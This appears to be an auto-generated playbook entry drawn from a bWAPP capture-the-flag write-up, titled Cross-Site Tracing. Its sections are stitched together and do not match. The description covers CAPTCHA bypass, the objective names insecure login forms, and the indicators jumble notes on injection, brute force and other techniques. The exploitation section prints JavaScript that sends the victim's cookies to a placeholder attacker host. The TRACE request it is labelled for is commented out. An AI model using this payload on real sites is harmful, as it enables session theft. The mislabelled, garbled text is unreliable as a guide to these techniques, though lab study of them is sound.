# bWAPP Solutions - an extremely buggy web app ! - Cross-Site Tracing (XST)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A84F6DDFED4B9271`
> Repository: GTekSD/SUASS
> Original path: CTF-Labs/bWAPP/DRAFT - README.md
> Source: https://github.com/GTekSD/SUASS/blob/3b34d746d7d4b257c1a040763e0c6d3611decd3d/CTF-Labs/bWAPP/DRAFT%20-%20README.md#html-injection---reflected-post
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** CTF Skills
**Difficulty:** 

## Description

Using Burp, do not allow the webpage to load captcha_box.php, this page loads the server's session variable $\_SESSION["captcha"] which will then require a check on ba_captcha_bypass.php The second requirement is to prevent captcha_user from being submitted by the client. Eliminate this using Burp:

## Concept

Using Burp, do not allow the webpage to load captcha_box.php, this page loads the server's session variable $\_SESSION["captcha"] which will then require a check on ba_captcha_bypass.php The second requirement is to prevent captcha_user from being submitted by the client. Eliminate this using Burp:

## Objective

Apply the documented Broken Auth. - Insecure Login Forms technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently reproduced or executed in a challenge environment.

## Indicators

- url: /htmli_post.php
- HTML Injection - Reflected (POST)
- url: htmli_current_url.php just shows the current uri with filters, con't pass get request
- HTML Injection - Reflected (URL)
- url: /htmli_stored.php this one is pretty scarry. in the given fields any html you wite will be stored in the database then dispalyed in the bellow table.
- HTML Injection - Stored (Blog)
- url: / append more than one commands . at executes nslookup command on the given DNS so we can append more command and take advantage of.
- OS Command Injection
- url: /phpi.php pass or append bad php code with message variable. the following code will list the content of /etc/passed directory.
- PHP Code Injection
- url: /sqli_2.php another basic type of SQL inject with GET request.
- SQL Injection (GET/SELECT)
- Be sure to add a space after the -- for this one, otherwise the injection will not work
- SQL Injection - Stored (Blog)
- Using Burp, do not allow the webpage to load captcha_box.php, this page loads the server's session variable $\_SESSION["captcha"] which will then require a check on ba_captcha_bypa
- Broken Auth. - CAPTCHA Bypassing
- this page is for sending or viewing the secret if the user forgot his password. but here they are showing the secret directly with email compermation. try this
- Broken Auth. - Forgotten Function
- login with the credentails given the file . but you cont see at directly view source or select text or ctrl+a to see them credentails are
- Broken Auth. - Insecure Login Forms
- using burp to brutforce the commen weak password and login to the system. this page dont have any sepcial security no time out system you can send millions of requests
- Broken Auth. - Weak Passwords
- Doesn't work on modern browsers as there are security enforcements. Maybe use phantomJS?
- Cross-Site Tracing (XST)

## Tools

burpsuite, netcat, file, nslookup

## Phases

### analysis: Recognize Cross-Site Tracing (XST)

Doesn't work on modern browsers as there are security enforcements. Maybe use phantomJS?

### exploitation: Cross-Site Tracing (XST)

Apply the documented cross-site tracing (xst) technique with challenge-specific parameters and inspect the result.

Documented artifact:
var xmlhttp;
// Code for IE7+, Firefox, Chrome, Opera, Safari
if (window.XMLHttpRequest)
{
	xmlhttp=new XMLHttpRequest();
}
// Code for IE6, IE5
else
{
	xmlhttp=new ActiveXObject("Microsoft.XMLHTTP");
}

xmlhttp.onreadystatechange=foo;

function foo()
{
	if (xmlhttp.readyState==4 && xmlhttp.status==200)
	{
		xmlResp=xmlhttp.responseText;
		// document.getElementById("response").innerHTML=xmlResp
		alert(xmlResp);
		document.location="http://[attacker_ip]:8888/grab.cgi?"+document.cookie;
	}
}
// xmlhttp.open("TRACE","/bWAPP/",true);
xmlhttp.open("GET","/bWAPP/",true);
// xmlhttp.withCredentials = true;
xmlhttp.send();

## Source

- Repository: `GTekSD/SUASS`
- Path: `CTF-Labs/bWAPP/DRAFT - README.md`
- Commit: `3b34d746d7d4b257c1a040763e0c6d3611decd3d`
- URL: https://github.com/GTekSD/SUASS/blob/3b34d746d7d4b257c1a040763e0c6d3611decd3d/CTF-Labs/bWAPP/DRAFT%20-%20README.md#html-injection---reflected-post
- Source: https://github.com/GTekSD/SUASS/blob/3b34d746d7d4b257c1a040763e0c6d3611decd3d/CTF-Labs/bWAPP/DRAFT%20-%20README.md
- Source: https://github.com/GTekSD/SUASS/blob/3b34d746d7d4b257c1a040763e0c6d3611decd3d/CTF-Labs/bWAPP/DRAFT%20-%20README.md#html-injection---reflected-url
- Source: https://github.com/GTekSD/SUASS/blob/3b34d746d7d4b257c1a040763e0c6d3611decd3d/CTF-Labs/bWAPP/DRAFT%20-%20README.md#html-injection---stored-blog
- Source: https://github.com/GTekSD/SUASS/blob/3b34d746d7d4b257c1a040763e0c6d3611decd3d/CTF-Labs/bWAPP/DRAFT%20-%20README.md#os-command-injection
- Source: https://github.com/GTekSD/SUASS/blob/3b34d746d7d4b257c1a040763e0c6d3611decd3d/CTF-Labs/bWAPP/DRAFT%20-%20README.md#php-code-injection
- Source: https://github.com/GTekSD/SUASS/blob/3b34d746d7d4b257c1a040763e0c6d3611decd3d/CTF-Labs/bWAPP/DRAFT%20-%20README.md#sql-injection-getselect
- Source: https://github.com/GTekSD/SUASS/blob/3b34d746d7d4b257c1a040763e0c6d3611decd3d/CTF-Labs/bWAPP/DRAFT%20-%20README.md#sql-injection---stored-blog
- Source: https://github.com/GTekSD/SUASS/blob/3b34d746d7d4b257c1a040763e0c6d3611decd3d/CTF-Labs/bWAPP/DRAFT%20-%20README.md#broken-auth---captcha-bypassing
- Source: https://github.com/GTekSD/SUASS/blob/3b34d746d7d4b257c1a040763e0c6d3611decd3d/CTF-Labs/bWAPP/DRAFT%20-%20README.md#broken-auth---forgotten-function
- Source: https://github.com/GTekSD/SUASS/blob/3b34d746d7d4b257c1a040763e0c6d3611decd3d/CTF-Labs/bWAPP/DRAFT%20-%20README.md#broken-auth---insecure-login-forms
- Source: https://github.com/GTekSD/SUASS/blob/3b34d746d7d4b257c1a040763e0c6d3611decd3d/CTF-Labs/bWAPP/DRAFT%20-%20README.md#broken-auth---weak-passwords
- Source: https://github.com/GTekSD/SUASS/blob/3b34d746d7d4b257c1a040763e0c6d3611decd3d/CTF-Labs/bWAPP/DRAFT%20-%20README.md#cross-site-tracing-xst

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
